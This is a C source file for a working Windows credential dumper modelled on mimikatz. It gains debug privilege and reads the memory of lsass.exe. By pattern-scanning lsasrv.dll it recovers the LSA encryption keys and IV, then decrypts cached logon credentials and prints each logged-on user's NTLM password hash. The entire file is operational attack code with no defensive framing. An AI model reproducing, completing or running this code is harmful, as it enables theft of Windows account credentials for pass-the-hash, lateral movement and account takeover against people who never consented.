//测试于win10 22H2
#include <windows.h>
#include <bcrypt.h>
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "advapi32.lib")
#include <locale.h>
#include <stddef.h>
#include <stdio.h>
#include <tlhelp32.h>

/* LsaInitializeProtectedMemory 特征码 */
static const BYTE g_Signature[] = { 0x83, 0x64, 0x24, 0x30, 0x00, 0x48,
                                   0x8D, 0x45, 0xE0, 0x44, 0x8B, 0x4D,
                                   0xD8, 0x48, 0x8D, 0x15 };
#define SIG_LEN 16

#define OFF_IV 64
#define OFF_3DES (-92)
#define OFF_AES 13

#define RIP_SEARCH_RANGE 12

#define TAG_UUUR  0x55555552
#define TAG_MSSK  0x4D53534B

#define IV_LEN 16

/* WLsaEnumerateLogonSession 特征码*/
static const BYTE g_SignatureLogonSession[] = {
    0x33, 0xFF, 0x41, 0x89, 0x37, 0x4C, 0x8B, 0xF3, 0x45, 0x85, 0xC0, 0x74 };
#define SIG_LOGON_LEN 12

#define OFF_LOGSESSION_COUNT (-7)
#define OFF_LOGSESSION_LIST 20

static ULONG64 g_LogonSessionList = 0;
static ULONG64 g_LogonSessionListCount = 0;

typedef struct _KIWI_HARD_KEY {
    ULONG cbSecret;
    BYTE data[1];
} KIWI_HARD_KEY, *PKIWI_HARD_KEY;

typedef struct _KIWI_BCRYPT_KEY81 {
    ULONG size;
    ULONG tag;
    ULONG type;
    ULONG unk0;
    ULONG unk1;
    ULONG unk2;
    ULONG unk3;
    ULONG unk4;
    PVOID unk5;
    ULONG unk6;
    ULONG unk7;
    ULONG unk8;
    ULONG unk9;
    KIWI_HARD_KEY hardkey;
} KIWI_BCRYPT_KEY81, *PKIWI_BCRYPT_KEY81;

typedef struct _KIWI_BCRYPT_HANDLE_KEY {
    ULONG size;
    ULONG tag;
    PVOID hAlgorithm;
    PKIWI_BCRYPT_KEY81 key;
    PVOID unk0;
} KIWI_BCRYPT_HANDLE_KEY, *PKIWI_BCRYPT_HANDLE_KEY;

#if defined(__cplusplus) || (defined(_MSC_VER) && _MSC_VER >= 1900)
static_assert(sizeof(KIWI_BCRYPT_HANDLE_KEY) == 0x20,
    "HANDLE_KEY size != 0x20");
#else
C_ASSERT(sizeof(KIWI_BCRYPT_HANDLE_KEY) == 0x20);
#endif

typedef struct _LSA_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} LSA_UNICODE_STRING, *PLSA_UNICODE_STRING;

typedef struct _STRING {
    USHORT Length;
    USHORT MaximumLength;
    PCHAR Buffer;
} ANSI_STRING, *PANSI_STRING;

typedef struct _KIWI_MSV1_0_LIST_63 {
    struct _KIWI_MSV1_0_LIST_63* Flink;
    struct _KIWI_MSV1_0_LIST_63* Blink;
    PVOID unk0;
    ULONG unk1;
    PVOID unk2;
    ULONG unk3;
    ULONG unk4;
    ULONG unk5;
    HANDLE hSemaphore6;
    PVOID unk7;
    HANDLE hSemaphore8;
    PVOID unk9;
    PVOID unk10;
    ULONG unk11;
    ULONG unk12;
    PVOID unk13;
    LUID LocallyUniqueIdentifier;
    LUID SecondaryLocallyUniqueIdentifier;
    BYTE waza[12];
    LSA_UNICODE_STRING UserName;
    LSA_UNICODE_STRING Domaine;
    PVOID unk14;
    PVOID unk15;
    LSA_UNICODE_STRING Type;
    PSID pSid;
    ULONG LogonType;
    PVOID unk18;
    ULONG Session;
    LARGE_INTEGER LogonTime;
    LSA_UNICODE_STRING LogonServer;
    struct _KIWI_MSV1_0_CREDENTIALS* Credentials;
    PVOID unk19;
    PVOID unk20;
    PVOID unk21;
    ULONG unk22;
    ULONG unk23;
    ULONG unk24;
    ULONG unk25;
    ULONG unk26;
    PVOID unk27;
    PVOID unk28;
    PVOID unk29;
    PVOID CredentialManager;
} KIWI_MSV1_0_LIST_63, *PKIWI_MSV1_0_LIST_63;

typedef struct _KIWI_MSV1_0_CREDENTIALS {
    struct _KIWI_MSV1_0_CREDENTIALS* next;
    DWORD AuthenticationPackageId;
    struct _KIWI_MSV1_0_PRIMARY_CREDENTIALS* PrimaryCredentials;
} KIWI_MSV1_0_CREDENTIALS, *PKIWI_MSV1_0_CREDENTIALS;

typedef struct _KIWI_MSV1_0_PRIMARY_CREDENTIALS {
    struct _KIWI_MSV1_0_PRIMARY_CREDENTIALS* next;
    ANSI_STRING Primary;
    LSA_UNICODE_STRING Credentials;
} KIWI_MSV1_0_PRIMARY_CREDENTIALS, *PKIWI_MSV1_0_PRIMARY_CREDENTIALS;

#pragma pack(push, 8)
typedef struct _MSV1_0_PRIMARY_CREDENTIAL_10_1607 {
    LSA_UNICODE_STRING LogonDomainName;
    LSA_UNICODE_STRING UserName;
    PVOID pNtlmCredIsoInProc;
    BOOLEAN isIso;
    BOOLEAN isNtOwfPassword;
    BOOLEAN isLmOwfPassword;
    BOOLEAN isShaOwPassword;
    BOOLEAN isDPAPIProtected;
    BYTE align0;
    BYTE align1;
    BYTE align2;
    DWORD unkD;
#pragma pack(push, 2)
    WORD isoSize;
    BYTE DPAPIProtected[16];
    DWORD align3;
#pragma pack(pop)
    BYTE NtOwfPassword[16];
    BYTE LmOwfPassword[16];
    BYTE ShaOwPassword[20];
} MSV1_0_PRIMARY_CREDENTIAL_10_1607, *PMSV1_0_PRIMARY_CREDENTIAL_10_1607;
#pragma pack(pop)

static BYTE g_IV[IV_LEN] = { 0 };
static BYTE g_3DesKey[64] = { 0 };
static ULONG g_3DesKeyLen = 0;
static BYTE g_AesKey[64] = { 0 };
static ULONG g_AesKeyLen = 0;

static BCRYPT_ALG_HANDLE g_h3DesAlg = NULL;
static BCRYPT_ALG_HANDLE g_hAesAlg = NULL;
static BCRYPT_KEY_HANDLE g_h3DesKeyHandle = NULL;
static BCRYPT_KEY_HANDLE g_hAesKeyHandle = NULL;

static BOOL ResolveRipRelative(HANDLE hProcess, ULONG64 InstructionAddr,
    ULONG64* pResolvedAddr);
static BOOL ResolveRipRelativeAuto(HANDLE hProcess, ULONG64 ExpectedAddr,
    int Range, ULONG64* pResolvedAddr);
static LONG64 ScanPattern(const BYTE* buffer, SIZE_T bufSize,
    const BYTE* pattern, SIZE_T patLen);

static BOOL EnablePrivilege(LPCWSTR lpName) {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;

    if (!OpenProcessToken(GetCurrentProcess(),
        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return FALSE;

    if (!LookupPrivilegeValueW(NULL, lpName, &tp.Privileges[0].Luid)) {
        CloseHandle(hToken);
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL bRet = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);
    return bRet && (GetLastError() == ERROR_SUCCESS);
}

static DWORD FindProcessId(LPCWSTR lpName) {
    DWORD dwPid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return 0;

    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, lpName) == 0) {
                dwPid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return dwPid;
}

static BOOL FindModuleInProcess(DWORD dwPid, LPCWSTR lpModule, ULONG64* pBase,
    ULONG* pSize) {
    BOOL bFound = FALSE;
    HANDLE hSnap =
        CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, dwPid);
    if (hSnap == INVALID_HANDLE_VALUE)
        return FALSE;

    MODULEENTRY32W me = { .dwSize = sizeof(me) };
    if (Module32FirstW(hSnap, &me)) {
        do {
            if (_wcsicmp(me.szModule, lpModule) == 0) {
                *pBase = (ULONG64)me.modBaseAddr;
                *pSize = me.modBaseSize;
                bFound = TRUE;
                break;
            }
        } while (Module32NextW(hSnap, &me));
    }
    CloseHandle(hSnap);
    return bFound;
}

static BOOL ReadFromRemote(HANDLE hProcess, ULONG64 addr, PVOID buf,
    SIZE_T size) {
    SIZE_T bytesRead;
    return ReadProcessMemory(hProcess, (LPCVOID)addr, buf, size, &bytesRead) &&
        (bytesRead == size);
}

static LONG64 ScanPattern(const BYTE* buffer, SIZE_T bufSize,
    const BYTE* pattern, SIZE_T patLen) {
    for (SIZE_T i = 0; i + patLen <= bufSize; i++) {
        if (memcmp(buffer + i, pattern, patLen) == 0)
            return (LONG64)i;
    }
    return -1;
}

static BOOL ResolveRipRelative(HANDLE hProcess, ULONG64 InstructionAddr,
    ULONG64* pResolvedAddr) {
    BYTE instr[7];
    if (!ReadFromRemote(hProcess, InstructionAddr, instr, sizeof(instr)))
        return FALSE;

    if ((instr[0] & 0xF0) == 0x40
        && (instr[1] == 0x8D || instr[1] == 0x8B)
        && (instr[2] & 0xC7) == 0x05) {

        INT32 disp = *(INT32*)(instr + 3);
        *pResolvedAddr = InstructionAddr + 7 + (LONG64)disp;
        return TRUE;
    }

    return FALSE;
}

static BOOL ResolveRipRelativeAuto(HANDLE hProcess, ULONG64 ExpectedAddr,
    int Range, ULONG64* pResolvedAddr) {
    BYTE buf[32];
    LONG64 windowStart = (LONG64)ExpectedAddr - Range;
    if (windowStart < 0)
        windowStart = 0;

    LONG64 windowSize = Range * 2 + 7;
    if (windowSize > (LONG64)sizeof(buf))
        windowSize = sizeof(buf);

    if (!ReadFromRemote(hProcess, (ULONG64)windowStart, buf, (SIZE_T)windowSize))
        return FALSE;

    LONG64 maxScan = windowSize - 7;
    LONG64 bestDist = (LONG64)Range + 100;
    BOOL found = FALSE;
    ULONG64 bestResolved = 0;

    for (LONG64 i = 0; i <= maxScan; i++) {
        if ((buf[i] & 0xF0) == 0x40
            && (buf[i + 1] == 0x8D || buf[i + 1] == 0x8B)
            && (buf[i + 2] & 0xC7) == 0x05) {

            ULONG64 instrAddr = (ULONG64)(windowStart + i);
            LONG64 dist = (LONG64)instrAddr - (LONG64)ExpectedAddr;
            if (dist < 0)
                dist = -dist;

            if (dist < bestDist) {
                bestDist = dist;
                INT32 disp = *(INT32*)(buf + i + 3);
                bestResolved = instrAddr + 7 + (LONG64)disp;
                found = TRUE;
            }
        }
    }

    if (found) {
        *pResolvedAddr = bestResolved;
        return TRUE;
    }

    return ResolveRipRelative(hProcess, ExpectedAddr, pResolvedAddr);
}

static void PrintHex(const BYTE* data, SIZE_T len) {
    for (SIZE_T i = 0; i < len; i++)
        printf("%02X ", data[i]);
    printf("\n");
}

static BOOL DumpKeyFromHandle(HANDLE hProcess, ULONG64 HandlePtrAddr,
    LPCSTR szKeyName) {
    ULONG64 hKeyAddr = 0;
    KIWI_BCRYPT_HANDLE_KEY hKey;
    KIWI_BCRYPT_KEY81 key81;
    BYTE keyData[64] = { 0 };

    if (!ReadFromRemote(hProcess, HandlePtrAddr, &hKeyAddr, sizeof(hKeyAddr))) {
        printf("  [!] Failed to read %s handle ptr (0x%p)\n", szKeyName,
            (void*)HandlePtrAddr);
        return FALSE;
    }
    if (!hKeyAddr) {
        printf("  [!] %s handle ptr is NULL\n", szKeyName);
        return FALSE;
    }

    if (!ReadFromRemote(hProcess, hKeyAddr, &hKey, sizeof(hKey))) {
        printf("  [!] Failed to read %s HANDLE_KEY\n", szKeyName);
        return FALSE;
    }

    if (hKey.tag != TAG_UUUR) {
        printf("  [!] %s Handle tag mismatch: expected 0x%08lX, got 0x%08lX\n",
            szKeyName, (ULONG)TAG_UUUR, (ULONG)hKey.tag);
        return FALSE;
    }

    ULONG64 pKey81 = (ULONG64)hKey.key;
    if (!pKey81) {
        printf("  [!] %s key ptr is NULL\n", szKeyName);
        return FALSE;
    }

    if (!ReadFromRemote(hProcess, pKey81, &key81, sizeof(key81))) {
        printf("  [!] Failed to read %s KEY81\n", szKeyName);
        return FALSE;
    }

    if (key81.tag != TAG_MSSK) {
        printf("  [!] %s Key81 tag mismatch: expected 0x%08lX, got 0x%08lX\n",
            szKeyName, (ULONG)TAG_MSSK, (ULONG)key81.tag);
        return FALSE;
    }

    ULONG cbSecret = key81.hardkey.cbSecret;

    if (cbSecret > sizeof(keyData)) {
        printf("  [!] %s key length invalid (%lu > %zu)\n", szKeyName, cbSecret,
            sizeof(keyData));
        return FALSE;
    }

    ULONG64 dataAddr = pKey81 + offsetof(KIWI_BCRYPT_KEY81, hardkey) +
        offsetof(KIWI_HARD_KEY, data);

    if (!ReadFromRemote(hProcess, dataAddr, keyData, cbSecret)) {
        printf("  [!] Failed to read %s key data @ 0x%p\n", szKeyName, (void*)dataAddr);
        return FALSE;
    }

    printf("  [+] %s (%lu bytes): ", szKeyName, cbSecret);
    PrintHex(keyData, cbSecret);

    if (strcmp(szKeyName, "3DES") == 0) {
        memcpy(g_3DesKey, keyData, cbSecret);
        g_3DesKeyLen = cbSecret;
    } else if (strcmp(szKeyName, "AES") == 0) {
        memcpy(g_AesKey, keyData, cbSecret);
        g_AesKeyLen = cbSecret;
    }

    return TRUE;
}

static USHORT ReadRemoteUnicodeString(HANDLE hProcess, ULONG64 pRemoteStr,
    WCHAR* pLocalBuf, SIZE_T cbBuf) {
    LSA_UNICODE_STRING remoteStr;

    if (!ReadFromRemote(hProcess, pRemoteStr, &remoteStr, sizeof(remoteStr)))
        return 0;

    if (remoteStr.Length == 0 || remoteStr.Buffer == NULL)
        return 0;

    if (remoteStr.Length > cbBuf)
        remoteStr.Length = (USHORT)cbBuf;

    if (!ReadFromRemote(hProcess, (ULONG64)remoteStr.Buffer, pLocalBuf,
        remoteStr.Length))
        return 0;

    return remoteStr.Length;
}

static USHORT ReadRemoteAnsiString(HANDLE hProcess, ULONG64 pRemoteStr,
    CHAR* pLocalBuf, SIZE_T cbBuf) {
    ANSI_STRING remoteStr;

    if (!ReadFromRemote(hProcess, pRemoteStr, &remoteStr, sizeof(remoteStr)))
        return 0;

    if (remoteStr.Length == 0 || remoteStr.Buffer == NULL)
        return 0;

    if (remoteStr.Length > cbBuf)
        remoteStr.Length = (USHORT)cbBuf;

    if (!ReadFromRemote(hProcess, (ULONG64)remoteStr.Buffer, pLocalBuf,
        remoteStr.Length))
        return 0;

    return remoteStr.Length;
}

static BOOL InitLocalDecryptHandles(void) {
    NTSTATUS status;

    status = BCryptOpenAlgorithmProvider(&g_h3DesAlg, BCRYPT_3DES_ALGORITHM, NULL, 0);
    if (status != 0) {
        printf("[!] BCryptOpenAlgorithmProvider(3DES) failed: 0x%08lX\n", status);
        return FALSE;
    }

    status = BCryptSetProperty(g_h3DesAlg, BCRYPT_CHAINING_MODE,
        (PUCHAR)L"ChainingModeCBC", sizeof(L"ChainingModeCBC"), 0);
    if (status != 0) {
        printf("[!] BCryptSetProperty(3DES CBC) failed: 0x%08lX\n", status);
        return FALSE;
    }

    status = BCryptGenerateSymmetricKey(g_h3DesAlg, &g_h3DesKeyHandle, NULL, 0,
        g_3DesKey, g_3DesKeyLen, 0);
    if (status != 0) {
        printf("[!] BCryptGenerateSymmetricKey(3DES) failed: 0x%08lX\n", status);
        return FALSE;
    }

    status = BCryptOpenAlgorithmProvider(&g_hAesAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (status != 0) {
        printf("[!] BCryptOpenAlgorithmProvider(AES) failed: 0x%08lX\n", status);
        return FALSE;
    }

    status = BCryptSetProperty(g_hAesAlg, BCRYPT_CHAINING_MODE,
        (PUCHAR)L"ChainingModeCFB", sizeof(L"ChainingModeCFB"), 0);
    if (status != 0) {
        printf("[!] BCryptSetProperty(AES CFB) failed: 0x%08lX\n", status);
        return FALSE;
    }

    status = BCryptGenerateSymmetricKey(g_hAesAlg, &g_hAesKeyHandle, NULL, 0,
        g_AesKey, g_AesKeyLen, 0);
    if (status != 0) {
        printf("[!] BCryptGenerateSymmetricKey(AES) failed: 0x%08lX\n", status);
        return FALSE;
    }

    return TRUE;
}

static void CleanupDecryptHandles(void) {
    if (g_h3DesKeyHandle) BCryptDestroyKey(g_h3DesKeyHandle);
    if (g_hAesKeyHandle)  BCryptDestroyKey(g_hAesKeyHandle);
    if (g_h3DesAlg)       BCryptCloseAlgorithmProvider(g_h3DesAlg, 0);
    if (g_hAesAlg)        BCryptCloseAlgorithmProvider(g_hAesAlg, 0);
    g_h3DesKeyHandle = g_hAesKeyHandle = NULL;
    g_h3DesAlg = g_hAesAlg = NULL;
}

static ULONG DecryptCredentialBlob(PUCHAR pBuffer, ULONG cbMemory, PUCHAR pIV) {
    NTSTATUS status;
    ULONG cbResult = 0;
    BYTE localIV[IV_LEN];

    memcpy(localIV, pIV, IV_LEN);

    if (cbMemory % 8 != 0) {
        if (!g_hAesKeyHandle) {
            printf("[!] AES key handle not initialized\n");
            return 0;
        }
        status = BCryptDecrypt(g_hAesKeyHandle, pBuffer, cbMemory, NULL, localIV,
            IV_LEN, pBuffer, cbMemory, &cbResult, 0);
        if (status != 0) {
            printf("[!] AES decrypt failed (len=%lu): 0x%08lX\n", cbMemory, status);
            return 0;
        }
    } else {
        if (!g_h3DesKeyHandle) {
            printf("[!] 3DES key handle not initialized\n");
            return 0;
        }
        status = BCryptDecrypt(g_h3DesKeyHandle, pBuffer, cbMemory, NULL, localIV, 8,
            pBuffer, cbMemory, &cbResult, 0);
        if (status != 0) {
            printf("[!] 3DES decrypt failed (len=%lu): 0x%08lX\n", cbMemory, status);
            return 0;
        }
    }

    return cbResult;
}

static void TraverseLogonSessionList(HANDLE hProcess) {
    if (g_LogonSessionList == 0 || g_LogonSessionListCount == 0) {
        printf("[!] LogonSessionList not initialized\n");
        return;
    }

    for (ULONG i = 0; i < g_LogonSessionListCount; i++) {
        ULONG64 bucketAddr = g_LogonSessionList + i * sizeof(LIST_ENTRY);
        LIST_ENTRY sentinel;

        if (!ReadFromRemote(hProcess, bucketAddr, &sentinel, sizeof(sentinel)))
            continue;

        ULONG64 nodeAddr = (ULONG64)sentinel.Flink;
        ULONG traverseCount = 0;

        while (nodeAddr != bucketAddr && traverseCount < 1000) {
            KIWI_MSV1_0_LIST_63 sessionNode;
            if (!ReadFromRemote(hProcess, nodeAddr, &sessionNode,
                sizeof(sessionNode)))
                break;

            WCHAR userName[256] = { 0 };
            WCHAR domainName[256] = { 0 };
            ReadRemoteUnicodeString(
                hProcess, nodeAddr + offsetof(KIWI_MSV1_0_LIST_63, UserName),
                userName, sizeof(userName) - 2);
            ReadRemoteUnicodeString(hProcess,
                nodeAddr + offsetof(KIWI_MSV1_0_LIST_63, Domaine),
                domainName, sizeof(domainName) - 2);

            BOOL printedSession = FALSE;

            ULONG64 credAddr = (ULONG64)sessionNode.Credentials;
            while (credAddr != 0) {
                KIWI_MSV1_0_CREDENTIALS credNode;
                if (!ReadFromRemote(hProcess, credAddr, &credNode, sizeof(credNode)))
                    break;

                ULONG64 primaryAddr = (ULONG64)credNode.PrimaryCredentials;
                while (primaryAddr != 0) {
                    KIWI_MSV1_0_PRIMARY_CREDENTIALS primaryNode;
                    if (!ReadFromRemote(hProcess, primaryAddr, &primaryNode,
                        sizeof(primaryNode)))
                        break;

                    CHAR primaryType[64] = { 0 };
                    ReadRemoteAnsiString(
                        hProcess,
                        primaryAddr + offsetof(KIWI_MSV1_0_PRIMARY_CREDENTIALS, Primary),
                        primaryType, sizeof(primaryType) - 1);

                    if (strcmp(primaryType, "Primary") == 0) {
                        ULONG cbMemory = primaryNode.Credentials.Length;
                        ULONG64 pMemory = (ULONG64)primaryNode.Credentials.Buffer;

                        if (cbMemory > 0 && pMemory != 0) {
                            PUCHAR pBuffer = (PUCHAR)malloc(cbMemory);
                            if (pBuffer &&
                                ReadFromRemote(hProcess, pMemory, pBuffer, cbMemory)) {
                                ULONG cbDecrypted =
                                    DecryptCredentialBlob(pBuffer, cbMemory, g_IV);
                                if (cbDecrypted > 0) {
                                    MSV1_0_PRIMARY_CREDENTIAL_10_1607* pPlain =
                                        (MSV1_0_PRIMARY_CREDENTIAL_10_1607*)pBuffer;

                                    if (pPlain->isNtOwfPassword) {
                                        if (!printedSession) {
                                            printf("\n[Session] LUID=%08lX-%08lX  User=%ws  "
                                                "Domain=%ws  Type=%lu\n",
                                                sessionNode.LocallyUniqueIdentifier.HighPart,
                                                sessionNode.LocallyUniqueIdentifier.LowPart,
                                                userName, domainName, sessionNode.LogonType);
                                            printedSession = TRUE;
                                        }
                                        printf("    [+] NTLM Hash: ");
                                        PrintHex(pPlain->NtOwfPassword, 16);
                                    }
                                }
                                free(pBuffer);
                            }
                        }
                    }

                    primaryAddr = (ULONG64)primaryNode.next;
                }

                credAddr = (ULONG64)credNode.next;
            }

            nodeAddr = (ULONG64)sessionNode.Flink;
            traverseCount++;
        }
    }
}

int main(int argc, char** argv) {
    DWORD dwPid;
    HANDLE hProcess = NULL;
    ULONG64 LsasrvBase = 0;
    ULONG LsasrvSize = 0;
    BYTE* pModuleBuf = NULL;
    LONG64 iPatternOff = -1;
    ULONG64 PatternAddr = 0;
    ULONG64 AddrIV, Addr3Des, AddrAes;
    int exitCode = 1;

    setlocale(LC_ALL, "");
    SetConsoleOutputCP(CP_UTF8);

    if (argc >= 2) {
        dwPid = (DWORD)strtoul(argv[1], NULL, 0);
    } else {
        dwPid = FindProcessId(L"lsass.exe");
        if (!dwPid) {
            printf("[!] lsass.exe not found. Specify PID: %s <PID>\n", argv[0]);
            return 1;
        }
    }

    if (!EnablePrivilege(L"SeDebugPrivilege")) {
        printf("[!] SeDebugPrivilege failed (admin required), err=%lu\n", GetLastError());
        return 1;
    }

    hProcess = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, dwPid);
    if (!hProcess) {
        printf("[!] OpenProcess failed: 0x%08lX\n", GetLastError());
        return 1;
    }

    if (!FindModuleInProcess(dwPid, L"lsasrv.dll", &LsasrvBase, &LsasrvSize)) {
        printf("[!] lsasrv.dll not found in process\n");
        goto cleanup;
    }

    pModuleBuf = (BYTE*)malloc(LsasrvSize);
    if (!pModuleBuf) {
        printf("[!] malloc failed (%zu bytes)\n", (size_t)LsasrvSize);
        goto cleanup;
    }

    if (!ReadFromRemote(hProcess, LsasrvBase, pModuleBuf, LsasrvSize)) {
        printf("[!] Failed to read lsasrv.dll image (0x%08lX)\n", GetLastError());
        goto cleanup;
    }

    iPatternOff = ScanPattern(pModuleBuf, LsasrvSize, g_Signature, SIG_LEN);
    if (iPatternOff < 0) {
        printf("[!] Signature not found — lsasrv.dll version mismatch\n");
        goto cleanup;
    }

    PatternAddr = LsasrvBase + (ULONG64)iPatternOff;

    if (!ResolveRipRelativeAuto(hProcess, PatternAddr + OFF_IV, RIP_SEARCH_RANGE,
        &AddrIV)) {
        printf("[!] Failed to resolve IV address\n");
        goto cleanup;
    }

    if (!ResolveRipRelativeAuto(hProcess, PatternAddr + OFF_3DES,
        RIP_SEARCH_RANGE, &Addr3Des)) {
        printf("[!] Failed to resolve 3DES handle address\n");
        goto cleanup;
    }

    if (!ResolveRipRelativeAuto(hProcess, PatternAddr + OFF_AES, RIP_SEARCH_RANGE,
        &AddrAes)) {
        printf("[!] Failed to resolve AES handle address\n");
        goto cleanup;
    }

    {
        BYTE iv[IV_LEN];
        if (!ReadFromRemote(hProcess, AddrIV, iv, sizeof(iv))) {
            printf("[!] Failed to read IV\n");
            goto cleanup;
        }
        memcpy(g_IV, iv, IV_LEN);
        printf("[+] IV: ");
        PrintHex(iv, IV_LEN);
    }

    if (!DumpKeyFromHandle(hProcess, Addr3Des, "3DES")) {
        printf("[!] 3DES key extraction failed\n");
        goto cleanup;
    }

    if (!DumpKeyFromHandle(hProcess, AddrAes, "AES")) {
        printf("[!] AES key extraction failed\n");
        goto cleanup;
    }

    LONG64 iLogonOff = ScanPattern(pModuleBuf, LsasrvSize,
        g_SignatureLogonSession, SIG_LOGON_LEN);
    if (iLogonOff >= 0) {
        ULONG64 LogonPatternAddr = LsasrvBase + (ULONG64)iLogonOff;

        ULONG64 AddrCountGlobal;
        if (ResolveRipRelativeAuto(hProcess,
            LogonPatternAddr + OFF_LOGSESSION_COUNT,
            RIP_SEARCH_RANGE, &AddrCountGlobal)) {
            ReadFromRemote(hProcess, AddrCountGlobal, &g_LogonSessionListCount,
                sizeof(g_LogonSessionListCount));
        }

        ResolveRipRelativeAuto(hProcess,
            LogonPatternAddr + OFF_LOGSESSION_LIST,
            RIP_SEARCH_RANGE, &g_LogonSessionList);
    }

    if (!InitLocalDecryptHandles()) {
        printf("[!] BCrypt init failed\n");
        goto cleanup;
    }

    if (g_LogonSessionList != 0 && g_LogonSessionListCount != 0) {
        TraverseLogonSessionList(hProcess);
    } else {
        printf("[!] LogonSessionList not located, skipping traversal\n");
    }

    exitCode = 0;

cleanup:
    CleanupDecryptHandles();
    if (pModuleBuf) free(pModuleBuf);
    if (hProcess) CloseHandle(hProcess);
    return exitCode;
}
